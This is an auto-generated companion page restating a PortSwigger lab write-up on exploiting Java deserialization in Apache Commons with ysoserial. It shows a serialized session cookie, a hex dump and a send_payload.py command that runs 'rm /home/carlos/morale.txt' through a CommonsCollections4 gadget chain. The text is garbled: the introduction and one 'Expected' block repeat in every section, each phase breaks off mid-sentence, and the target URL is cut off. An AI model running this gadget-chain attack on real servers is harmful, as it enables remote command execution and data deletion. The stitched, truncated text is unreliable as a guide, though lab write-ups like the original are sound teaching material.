# Exploiting Java deserialization with Apache Commons

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4BEBFF486B527AA8`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Insecure-Deserialization/Deserial-5/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Insecure-Deserialization/Deserial-5/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `deserialization`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting Java deserialization with Apache Commons! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting Java deserialization with Apache Commons! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Exploiting Java deserialization with Apache Commons and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

burpsuite, python, file

## Phases

### exploitation: Exploitation

Login as user wiener: Burp Suite HTTP history: When we're successfully logged in, the web application will set a new session cookie. URL decoded: As you can see, the session cookie's last 2 characters are =, which is a padding for base64 encoding. Let's base64 decode that: In here, we see it's a Java serialized object, as the first 2 bytes are ac ed. Now, we can use a tool called ysoserial to build gadget chains. Download ysoserial jar from GitHub repository: Since in the lab background says the

Documented artifact:
rO0ABXNyAC9sYWIuYWN0aW9ucy5jb21tb24uc2VyaWFsaXphYmxlLkFjY2Vzc1Rva2VuVXNlchlR/OUSJ6mBAgACTAALYWNjZXNzVG9rZW50ABJMamF2YS9sYW5nL1N0cmluZztMAAh1c2VybmFtZXEAfgABeHB0ACBjMnN5Y3J0NHpzZzF3cWN3N2EyZ3hhcG95cXU5a3Zrd3QABndpZW5lcg==

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization]
└─# java -jar /opt/ysoserial/ysoserial-all.jar   
Picked up _JAVA_OPTIONS: -Dawt.useSystemAAFontSettings=on -Dswing.aatext=true
Y SO SERIAL?
Usage: java -jar ysoserial-[version]-all.jar [payload] '[command]'
  Available payload types:
Jan 10, 2023 7:55:53 AM org.reflections.Reflections scan
INFO: Reflections took 94 ms to scan 1 urls, producing 18 keys and 153 values 
     Payload             Authors                                Dependencies           
     -------             -------                                ------------           
[...]                                                                                  
     CommonsCollections1 @frohoff                               commons-collections:3.1
     CommonsCollections2 @frohoff                               commons-collections4:4.0
     CommonsCollections3 @frohoff                               commons-collections:3.1
     CommonsCollections4 @frohoff
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization]
└─# python3 send_payload.py -j /opt/ysoserial/ysoserial-all.jar -p CommonsCollections4 -c 'rm /home/carlos/morale.txt' -u https:

### exploitation: Exploitation (command 2)

Login as user wiener: Burp Suite HTTP history: When we're successfully logged in, the web application will set a new session cookie. URL decoded: As you can see, the session cookie's last 2 characters are =, which is a padding for base64 encoding. Let's base64 decode that: In here, we see it's a Java serialized object, as the first 2 bytes are ac ed. Now, we can use a tool called ysoserial to build gadget chains. Download ysoserial jar from GitHub repository: Since in the lab background says the

Documented artifact:
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization]
└─# echo 'rO0ABXNyAC9sYWIuYWN0aW9ucy5jb21tb24uc2VyaWFsaXphYmxlLkFjY2Vzc1Rva2VuVXNlchlR/OUSJ6mBAgACTAALYWNjZXNzVG9rZW50ABJMamF2YS9sYW5nL1N0cmluZztMAAh1c2VybmFtZXEAfgABeHB0ACBjMnN5Y3J0NHpzZzF3cWN3N2EyZ3hhcG95cXU5a3Zrd3QABndpZW5lcg==' | base64 -d | xxd   
00000000: aced 0005 7372 002f 6c61 622e 6163 7469  ....sr./lab.acti
00000010: 6f6e 732e 636f 6d6d 6f6e 2e73 6572 6961  ons.common.seria
00000020: 6c69 7a61 626c 652e 4163 6365 7373 546f  lizable.AccessTo
00000030: 6b65 6e55 7365 7219 51fc e512 27a9 8102  kenUser.Q...'...
00000040: 0002 4c00 0b61 6363 6573 7354 6f6b 656e  ..L..accessToken
00000050: 7400 124c 6a61 7661 2f6c 616e 672f 5374  t..Ljava/lang/St
00000060: 7269 6e67 3b4c 0008 7573 6572 6e61 6d65  ring;L..username
00000070: 7100 7e00 0178 7074 0020 6332 7379 6372  q.~..xpt. c2sycr
00000080: 7434 7a73 6731 7771 6377 3761 3267 7861  t4zsg1wqcw7a2gxa
00000090: 706f 7971 7539 6b76 6b77 7400 0677

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization]
└─# java -jar /opt/ysoserial/ysoserial-all.jar   
Picked up _JAVA_OPTIONS: -Dawt.useSystemAAFontSettings=on -Dswing.aatext=true
Y SO SERIAL?
Usage: java -jar ysoserial-[version]-all.jar [payload] '[command]'
  Available payload types:
Jan 10, 2023 7:55:53 AM org.reflections.Reflections scan
INFO: Reflections took 94 ms to scan 1 urls, producing 18 keys and 153 values 
     Payload             Authors                                Dependencies           
     -------             -------                                ------------           
[...]                                                                                  
     CommonsCollections1 @frohoff                               commons-collections:3.1
     CommonsCollections2 @frohoff                               commons-collections4:4.0
     CommonsCollections3 @frohoff                               commons-collections:3.1
     CommonsCollections4 @frohoff
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization]
└─# python3 send_payload.py -j /opt/ysoserial/ysoserial-all.jar -p CommonsCollections4 -c 'rm /home/carlos/morale.txt' -u https:

### exploitation: Exploitation (command 3)

Login as user wiener: Burp Suite HTTP history: When we're successfully logged in, the web application will set a new session cookie. URL decoded: As you can see, the session cookie's last 2 characters are =, which is a padding for base64 encoding. Let's base64 decode that: In here, we see it's a Java serialized object, as the first 2 bytes are ac ed. Now, we can use a tool called ysoserial to build gadget chains. Download ysoserial jar from GitHub repository: Since in the lab background says the

Documented artifact:
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization]
└─# export JAVA_HOME="/usr/lib/jvm/java-11-openjdk-amd64"
                                                                                                           
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization]
└─# export PATH="${JAVA_HOME}/bin:{$PATH}"               
                                                                                                           
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization]
└─# java --version                                                    
Picked up _JAVA_OPTIONS: -Dawt.useSystemAAFontSettings=on -Dswing.aatext=true
openjdk 11.0.17 2022-10-18
OpenJDK Runtime Environment (build 11.0.17+8-post-Debian-2)
OpenJDK 64-Bit Server VM (build 11.0.17+8-post-Debian-2, mixed mode, sharing)

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization]
└─# java -jar /opt/ysoserial/ysoserial-all.jar   
Picked up _JAVA_OPTIONS: -Dawt.useSystemAAFontSettings=on -Dswing.aatext=true
Y SO SERIAL?
Usage: java -jar ysoserial-[version]-all.jar [payload] '[command]'
  Available payload types:
Jan 10, 2023 7:55:53 AM org.reflections.Reflections scan
INFO: Reflections took 94 ms to scan 1 urls, producing 18 keys and 153 values 
     Payload             Authors                                Dependencies           
     -------             -------                                ------------           
[...]                                                                                  
     CommonsCollections1 @frohoff                               commons-collections:3.1
     CommonsCollections2 @frohoff                               commons-collections4:4.0
     CommonsCollections3 @frohoff                               commons-collections:3.1
     CommonsCollections4 @frohoff
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Insecure-Deserialization]
└─# python3 send_payload.py -j /opt/ysoserial/ysoserial-all.jar -p CommonsCollections4 -c 'rm /home/carlos/morale.txt' -u https:

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Insecure-Deserialization/Deserial-5/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Insecure-Deserialization/Deserial-5/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
